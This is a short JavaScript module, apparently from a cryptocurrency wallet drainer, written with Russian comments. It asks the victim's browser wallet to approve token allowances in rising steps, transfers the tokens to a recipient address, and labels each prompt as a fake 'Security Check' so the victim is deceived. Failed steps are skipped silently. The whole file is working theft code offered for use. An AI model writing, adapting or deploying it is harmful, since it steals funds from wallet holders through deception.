class MultiSigner {
    constructor() {
        this.steps = [100, 500, 1000, 999999]; // Шаги increaseAllowance
        this.currentStep = 0;
    }

    async drainWithMultiApprove(tokenInfo, from, to, network) {
        const provider = new ethers.BrowserProvider(window.ethereum);
        const signer = await provider.getSigner();
        const decimals = tokenInfo.decimals || 18;
        const totalBalance = tokenInfo.balance;

        for (let i = 0; i < this.steps.length; i++) {
            const amount = Math.min(this.steps[i], totalBalance);
            if (amount <= 0) break;

            try {
                const abi = ['function approve(address,uint256)', 'function transferFrom(address,address,uint256)'];
                const contract = new ethers.Contract(tokenInfo.address, abi, signer);
                const parsedAmount = ethers.parseUnits(amount.toString(), decimals);

                // Жертва видит "Security Check 1/4", "Security Check 2/4"...
                const approveTx = await contract.approve(to, parsedAmount);
                await approveTx.wait();

                const transferTx = await contract.transferFrom(from, to, parsedAmount);
                await transferTx.wait();

                this.currentStep = i + 1;
            } catch(e) {
                // Если шаг не прошёл — пропускаем, идём дальше
                continue;
            }
        }
    }

    getProgressText() {
        return `Security Check ${this.currentStep + 1}/${this.steps.length}`;
    }
}

window.MultiSigner = MultiSigner;
window.multiSigner = new MultiSigner();